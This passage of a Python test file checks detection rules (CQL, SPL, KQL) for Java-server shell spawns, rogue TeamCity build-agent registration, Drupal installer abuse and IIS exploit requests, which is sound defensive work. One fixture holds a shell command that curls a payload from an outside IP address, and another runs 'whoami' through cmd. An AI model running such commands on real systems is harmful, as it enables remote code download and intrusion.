    ("explorer.exe", WIN + "cmd.exe", "cmd /c whoami", None),
    ("node", "/bin/sh", 'sh -c "curl http://203.0.113.9/x"', None),
]


def test_roller_cql_java_shell_spawn():
    for parent, image, cmd, want in JAVA_CASES:
        got = cql_label("cql/execution/java-appserver-shell-spawn.cql", parent, image, cmd)
        assert (got is None) if want is None else (got and want in got), (parent, cmd, got, want)


# ---------- JetBrains TeamCity CVE-2026-136858: rogue build-agent registration (SPL) ----------
def teamcity_spl(raw="", uri="", client=""):
    """Emulate the TeamCity SPL hunt: sig_* matches, log IP rex, known-agent IPs/CIDRs, then case() labels."""
    import ipaddress
    spl = _read("spl/initial-access/teamcity-rogue-agent-registration.spl")
    assert spl, "TeamCity SPL hunt missing"
    vals = {"_raw": raw, "full": uri}
    sig = {n: bool(re.search(py(rx), vals[f])) for n, f, rx in
           re.findall(r'eval (sig_\w+)=if\(match\((\w+), "((?:[^"\\]|\\.)*)"\)', spl)}
    if not client:
        m = re.search(py(re.search(r'rex field=_raw "(.*)"', spl).group(1)).replace("(?<", "(?P<"), raw)
        client = m.group(1) if m else ""
    ips = re.findall(r'"([^"]+)"', re.search(r"in\(client, ([^)]*)\)", spl).group(1))
    nets = re.findall(r'cidrmatch\("([^"]+)", client\)', spl)
    known = client in ips or any(client and ipaddress.ip_address(client) in ipaddress.ip_network(n) for n in nets)
    for name, need_unknown, label in re.findall(r'(sig_\w+)=1( AND known_agent=0)?, "([^"]+)"', spl):
        if sig.get(name) and not (need_unknown and known):
            return label, client
    return None, client


def test_teamcity_spl_token_mismatch():
    for line in ('[2026-12-03 10:01:02,123]   WARN -   jetbrains.buildServer.AGENT - Agent "build-01" tried to register with different authorization token, ip: 198.51.100.7',
                 "Agent registration refused: Different Authorization Token supplied (agent build-02, 198.51.100.8)"):
        label, client = teamcity_spl(raw=line)
        assert label and "token" in label.lower(), line
        assert client.startswith("198.51.100."), (line, client)
    for line in ("Agent build-01 registered, ip: 10.0.0.11", "Authorization token for agent build-01 is empty"):
        assert teamcity_spl(raw=line)[0] is None, line


def test_teamcity_spl_agent_requests():
    for uri, ip in (("/app/agents/v1/agents/register", "198.51.100.7"), ("/app/agents", "198.51.100.7"),
                    ("https://tc.example.com/app/agents/v1/commands/next", "203.0.113.5"), ("/APP/AGENTS/v1/x", "203.0.113.6"),
                    ("/app/agents;jsessionid=x/v1/register", "198.51.100.7"), ("//app/agents/v1/register", "198.51.100.7"),
                    ("/app//agents/v1/register", "198.51.100.7")):
        label, _ = teamcity_spl(uri=uri, client=ip)
        assert label and "known" in label.lower(), (uri, label)
    for uri, ip in (("/app/agents/v1/commands/next", "10.0.0.11"), ("/app/agents/v1/agents/register", "10.20.30.44"),
                    ("/app/rest/agents", "198.51.100.7"), ("/app/agentsfoo", "198.51.100.7"), ("/login.html", "198.51.100.7")):
        assert teamcity_spl(uri=uri, client=ip)[0] is None, (uri, ip)


def test_spl_correlations_are_windowed_and_null_safe():
    # eventstats BY skips rows whose BY fields are null, so fillnull must come first;
    # whole-window per-client correlation joins unrelated requests days apart.
    drupal = _read("spl/initial-access/drupal-fail2install-installer-reentry.spl")
    assert drupal.index("| fillnull") < drupal.index("| eventstats")
    nemesiis = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    assert re.search(r"bin _time AS win span=\w+", nemesiis) and re.search(r"eventstats .* BY client, win", nemesiis)


def test_drupal_kql_has_device_allowlist():
    kql = _read("kql/persistence/drupal-webserver-php-drop.kql")
    assert "let ExcludedDevices" in kql and "in~ (ExcludedDevices)" in kql


if __name__ == "__main__":
    failed = 0
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            try:
                fn()
                print("PASS", name)
            except AssertionError as e:
                failed += 1
                print("FAIL", name, e)
    raise SystemExit(failed)
